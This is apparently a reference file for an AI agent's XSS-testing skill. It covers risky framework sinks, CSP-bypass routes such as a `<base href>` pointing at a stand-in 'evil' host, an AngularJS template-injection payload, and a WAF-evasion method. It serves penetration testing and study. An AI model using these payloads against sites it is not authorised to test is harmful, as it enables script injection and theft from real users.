# xss: payload tables

Reference material for the `xss` skill, moved out of SKILL.md unchanged.

## Payload Tables — per context (continued)
### Framework notes that change the payload

| Framework | What changes |
|---|---|
| React | JSX escapes by default; look for `dangerouslySetInnerHTML`, `href={userInput}` |
| Angular | look for bypassing of the built-in sanitizer; `DomSanitizer.bypassSecurityTrust*` |
| Vue | `v-html` is the dangerous sink; attribute binding is safe |
| Svelte | `{@html ...}` is the dangerous sink |
| Markdown renderers | `javascript:` links and inline HTML pass-through vary by renderer version |

### CSP-aware payloads

When a CSP is present, payload choice follows the policy, not habit:

| CSP state | Path |
|---|---|
| `script-src 'unsafe-inline'` | everything above works |
| nonces present | reuse only if the nonce is static or predictable; otherwise a gadget or `base-uri` (`csp_bypass`) |
| `strict-dynamic` | an injected `<script>` in markup is not trusted; find a gadget in the page's own trusted JS that creates scripts from your data |
| `object-src 'none'` + no unsafe-inline | look for script gadgets in allowed frameworks (AngularJS templates) |
| `base-uri` unset | `<base href="https://evil/">` hijacks relative script loads |
| no `frame-ancestors` | clickjacking is a separate finding, not XSS |

AngularJS template injection where `angular` is on the page and CSP blocks
`unsafe-inline`:

```
{{constructor.constructor('alert(CANARY)')()}}
```

This is the standard CSP bypass path when the page loads AngularJS and CSP
blocks inline scripts but not eval (unsafe-eval allowed).

### Behind a WAF

A blocked payload is not a fixed bug. Confirm the block is the WAF, bisect the
token it keys on, then change tag/event/encoding shape — `waf_bypass`
(and `dalfox --waf-evasion`). Prove the result in the browser tool.
